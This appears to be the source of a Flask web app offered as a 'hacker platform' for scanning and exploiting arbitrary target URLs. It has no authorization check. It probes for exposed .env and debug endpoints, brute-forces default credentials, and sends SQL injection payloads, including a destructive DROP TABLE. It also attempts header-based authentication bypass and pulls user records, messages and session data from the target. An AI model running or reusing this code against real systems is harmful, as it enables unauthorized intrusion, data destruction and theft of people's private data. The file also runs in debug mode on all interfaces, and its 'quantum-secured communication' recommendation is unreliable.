from flask import Flask, render_template, request, jsonify
import requests, json, time, threading
from urllib.parse import urlparse
import socket, ssl, subprocess, re

app = Flask(__name__)
app.config['SECRET_KEY'] = 'penetration_testing_platform'

# Attack results storage
scan_results = {}
active_scans = {}

@app.route('/')
def index():
    return render_template('hacker_platform.html')

@app.route('/api/scan_target', methods=['POST'])
def scan_target():
    data = request.json
    target_url = data.get('target_url')
    scan_type = data.get('scan_type', 'basic')
    
    if not target_url:
        return jsonify({'error': 'Target URL required'}), 400
    
    scan_id = f"scan_{int(time.time())}"
    active_scans[scan_id] = {'status': 'running', 'target': target_url}
    
    # Start scan in background
    thread = threading.Thread(target=perform_scan, args=(scan_id, target_url, scan_type))
    thread.start()
    
    return jsonify({'scan_id': scan_id, 'status': 'started'})

def perform_scan(scan_id, target_url, scan_type):
    results = {
        'target': target_url,
        'scan_type': scan_type,
        'start_time': time.time(),
        'vulnerabilities': [],
        'endpoints': [],
        'exposed_data': {},
        'security_headers': {},
        'ssl_info': {}
    }
    
    try:
        # Basic reconnaissance
        results['endpoints'] = discover_endpoints(target_url)
        results['security_headers'] = check_security_headers(target_url)
        results['ssl_info'] = check_ssl_config(target_url)
        
        # Vulnerability scanning
        if scan_type in ['full', 'vulnerabilities']:
            results['vulnerabilities'] = scan_vulnerabilities(target_url)
            results['exposed_data'] = check_data_exposure(target_url)
        
        # Advanced attacks
        if scan_type == 'full':
            results['injection_tests'] = test_injections(target_url)
            results['authentication_bypass'] = test_auth_bypass(target_url)
        
        results['end_time'] = time.time()
        results['duration'] = results['end_time'] - results['start_time']
        
    except Exception as e:
        results['error'] = str(e)
    
    scan_results[scan_id] = results
    active_scans[scan_id]['status'] = 'completed'

def discover_endpoints(target_url):
    endpoints = []
    common_paths = [
        '/api', '/admin', '/debug', '/test', '/backup',
        '/api/debug', '/api/admin', '/api/users', '/api/messages',
        '/.env', '/config', '/status', '/health'
    ]
    
    for path in common_paths:
        try:
            response = requests.get(f"{target_url}{path}", timeout=5)
            endpoints.append({
                'path': path,
                'status_code': response.status_code,
                'content_length': len(response.content),
                'accessible': response.status_code < 400
            })
        except:
            pass
    
    return endpoints

def check_security_headers(target_url):
    security_headers = {
        'X-Frame-Options': False,
        'X-XSS-Protection': False,
        'X-Content-Type-Options': False,
        'Strict-Transport-Security': False,
        'Content-Security-Policy': False
    }
    
    try:
        response = requests.get(target_url, timeout=5)
        for header in security_headers:
            security_headers[header] = header in response.headers
    except:
        pass
    
    return security_headers

def check_ssl_config(target_url):
    ssl_info = {'ssl_enabled': False, 'certificate_valid': False}
    
    if target_url.startswith('https://'):
        try:
            parsed = urlparse(target_url)
            context = ssl.create_default_context()
            with socket.create_connection((parsed.hostname, 443), timeout=5) as sock:
                with context.wrap_socket(sock, server_hostname=parsed.hostname) as ssock:
                    ssl_info['ssl_enabled'] = True
                    ssl_info['certificate_valid'] = True
                    ssl_info['cipher'] = ssock.cipher()
        except:
            ssl_info['ssl_enabled'] = True
            ssl_info['certificate_valid'] = False
    
    return ssl_info

def scan_vulnerabilities(target_url):
    vulnerabilities = []
    
    # Check for debug endpoints
    debug_endpoints = ['/api/debug', '/debug', '/api/debug/messages', '/api/debug/all_data']
    for endpoint in debug_endpoints:
        try:
            response = requests.get(f"{target_url}{endpoint}", timeout=5)
            if response.status_code == 200:
                vulnerabilities.append({
                    'type': 'Information Disclosure',
                    'severity': 'HIGH',
                    'endpoint': endpoint,
                    'description': 'Debug endpoint exposes sensitive information',
                    'evidence': response.text[:200]
                })
        except:
            pass
    
    # Check for exposed configuration
    config_files = ['/.env', '/config.json', '/settings.py', '/web.config']
    for config_file in config_files:
        try:
            response = requests.get(f"{target_url}{config_file}", timeout=5)
            if response.status_code == 200:
                vulnerabilities.append({
                    'type': 'Configuration Exposure',
                    'severity': 'CRITICAL',
                    'endpoint': config_file,
                    'description': 'Configuration file accessible',
                    'evidence': 'Configuration file found'
                })
        except:
            pass
    
    # Check for weak authentication
    try:
        weak_creds = [
            ('admin', 'admin'), ('admin', 'password'), ('admin', '123456'),
            ('test', 'test'), ('guest', 'guest')
        ]
        
        for username, password in weak_creds:
            login_data = {'username': username, 'password': password}
            response = requests.post(f"{target_url}/api/login", json=login_data, timeout=5)
            
            if response.status_code == 200:
                vulnerabilities.append({
                    'type': 'Weak Authentication',
                    'severity': 'HIGH',
                    'endpoint': '/api/login',
                    'description': f'Weak credentials accepted: {username}:{password}',
                    'evidence': 'Login successful with weak credentials'
                })
                break
    except:
        pass
    
    return vulnerabilities

def check_data_exposure(target_url):
    exposed_data = {}
    
    # Check for exposed user data
    try:
        response = requests.get(f"{target_url}/api/users", timeout=5)
        if response.status_code == 200:
            data = response.json()
            exposed_data['users'] = {
                'count': len(data) if isinstance(data, list) else 'unknown',
                'sample': str(data)[:200] if data else 'No data'
            }
    except:
        pass
    
    # Check for exposed messages
    try:
        response = requests.get(f"{target_url}/api/messages", timeout=5)
        if response.status_code == 200:
            data = response.json()
            exposed_data['messages'] = {
                'count': len(data) if isinstance(data, list) else 'unknown',
                'sample': str(data)[:200] if data else 'No data'
            }
    except:
        pass
    
    return exposed_data

def test_injections(target_url):
    injection_results = []
    
    # SQL Injection test
    sql_payloads = ["' OR '1'='1", "'; DROP TABLE users; --", "' UNION SELECT * FROM users --"]
    
    for payload in sql_payloads:
        try:
            response = requests.get(f"{target_url}/api/search?q={payload}", timeout=5)
            if 'error' in response.text.lower() or 'sql' in response.text.lower():
                injection_results.append({
                    'type': 'SQL Injection',
                    'payload': payload,
                    'vulnerable': True,
                    'response': response.text[:100]
                })
        except:
            pass
    
    return injection_results

def test_auth_bypass(target_url):
    bypass_results = []
    
    # Test for authentication bypass
    bypass_attempts = [
        {'headers': {'X-Forwarded-For': '127.0.0.1'}},
        {'headers': {'X-Real-IP': '127.0.0.1'}},
        {'headers': {'Authorization': 'Bearer admin'}},
    ]
    
    for attempt in bypass_attempts:
        try:
            response = requests.get(f"{target_url}/api/admin", **attempt, timeout=5)
            if response.status_code == 200:
                bypass_results.append({
                    'method': 'Header Manipulation',
                    'successful': True,
                    'details': attempt
                })
        except:
            pass
    
    return bypass_results

@app.route('/api/scan_status/<scan_id>')
def get_scan_status(scan_id):
    if scan_id not in active_scans:
        return jsonify({'error': 'Scan not found'}), 404
    
    status = active_scans[scan_id]['status']
    
    if status == 'completed' and scan_id in scan_results:
        return jsonify({
            'status': 'completed',
            'results': scan_results[scan_id]
        })
    else:
        return jsonify({
            'status': status,
            'target': active_scans[scan_id]['target']
        })

@app.route('/api/exploit_target', methods=['POST'])
def exploit_target():
    data = request.json
    target_url = data.get('target_url')
    exploit_type = data.get('exploit_type')
    
    exploit_results = {}
    
    if exploit_type == 'debug_endpoint':
        exploit_results = exploit_debug_endpoint(target_url)
    elif exploit_type == 'weak_auth':
        exploit_results = exploit_weak_authentication(target_url)
    elif exploit_type == 'data_extraction':
        exploit_results = extract_sensitive_data(target_url)
    
    return jsonify(exploit_results)

def exploit_debug_endpoint(target_url):
    results = {'success': False, 'data': {}}
    
    debug_endpoints = ['/api/debug/all_data', '/api/debug/messages', '/debug']
    
    for endpoint in debug_endpoints:
        try:
            response = requests.get(f"{target_url}{endpoint}", timeout=5)
            if response.status_code == 200:
                results['success'] = True
                results['endpoint'] = endpoint
                results['data'] = response.json() if response.headers.get('content-type', '').startswith('application/json') else response.text
                break
        except:
            pass
    
    return results

def exploit_weak_authentication(target_url):
    results = {'success': False, 'credentials': None}
    
    weak_creds = [
        ('admin', 'admin'), ('admin', 'password'), ('admin', '123456'),
        ('test', 'test'), ('guest', 'guest'), ('user', 'user')
    ]
    
    for username, password in weak_creds:
        try:
            login_data = {'username': username, 'password': password}
            response = requests.post(f"{target_url}/api/login", json=login_data, timeout=5)
            
            if response.status_code == 200:
                results['success'] = True
                results['credentials'] = {'username': username, 'password': password}
                results['session_data'] = response.json()
                break
        except:
            pass
    
    return results

def extract_sensitive_data(target_url):
    results = {'success': False, 'extracted_data': {}}
    
    data_endpoints = [
        '/api/users', '/api/messages', '/api/contacts',
        '/api/debug/all_data', '/backup', '/export'
    ]
    
    for endpoint in data_endpoints:
        try:
            response = requests.get(f"{target_url}{endpoint}", timeout=5)
            if response.status_code == 200:
                results['success'] = True
                results['extracted_data'][endpoint] = {
                    'size': len(response.content),
                    'content_type': response.headers.get('content-type', 'unknown'),
                    'sample': response.text[:500]
                }
        except:
            pass
    
    return results

@app.route('/api/generate_report/<scan_id>')
def generate_report(scan_id):
    if scan_id not in scan_results:
        return jsonify({'error': 'Scan results not found'}), 404
    
    results = scan_results[scan_id]
    
    # Calculate risk score
    risk_score = 0
    for vuln in results.get('vulnerabilities', []):
        if vuln['severity'] == 'CRITICAL':
            risk_score += 10
        elif vuln['severity'] == 'HIGH':
            risk_score += 7
        elif vuln['severity'] == 'MEDIUM':
            risk_score += 4
        elif vuln['severity'] == 'LOW':
            risk_score += 1
    
    risk_level = 'LOW'
    if risk_score >= 20:
        risk_level = 'CRITICAL'
    elif risk_score >= 10:
        risk_level = 'HIGH'
    elif risk_score >= 5:
        risk_level = 'MEDIUM'
    
    report = {
        'scan_id': scan_id,
        'target': results['target'],
        'scan_duration': results.get('duration', 0),
        'risk_score': risk_score,
        'risk_level': risk_level,
        'vulnerability_count': len(results.get('vulnerabilities', [])),
        'critical_issues': [v for v in results.get('vulnerabilities', []) if v['severity'] == 'CRITICAL'],
        'recommendations': generate_recommendations(results),
        'executive_summary': generate_executive_summary(results, risk_level)
    }
    
    return jsonify(report)

def generate_recommendations(results):
    recommendations = []
    
    if any(v['type'] == 'Information Disclosure' for v in results.get('vulnerabilities', [])):
        recommendations.append('Remove or secure debug endpoints')
    
    if any(v['type'] == 'Weak Authentication' for v in results.get('vulnerabilities', [])):
        recommendations.append('Implement strong password policies')
    
    if not results.get('security_headers', {}).get('X-Frame-Options'):
        recommendations.append('Add security headers (X-Frame-Options, CSP, etc.)')
    
    if not results.get('ssl_info', {}).get('ssl_enabled'):
        recommendations.append('Enable HTTPS/SSL encryption')
    
    recommendations.append('Implement quantum-secured communication for ultimate security')
    
    return recommendations

def generate_executive_summary(results, risk_level):
    vuln_count = len(results.get('vulnerabilities', []))
    
    if risk_level == 'CRITICAL':
        return f"CRITICAL security issues found. {vuln_count} vulnerabilities detected including data exposure and authentication bypass. Immediate action required."
    elif risk_level == 'HIGH':
        return f"HIGH risk security issues identified. {vuln_count} vulnerabilities found that could lead to data compromise."
    elif risk_level == 'MEDIUM':
        return f"MEDIUM risk issues detected. {vuln_count} vulnerabilities found that should be addressed."
    else:
        return f"LOW risk assessment. {vuln_count} minor issues identified for improvement."

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=4000, debug=True)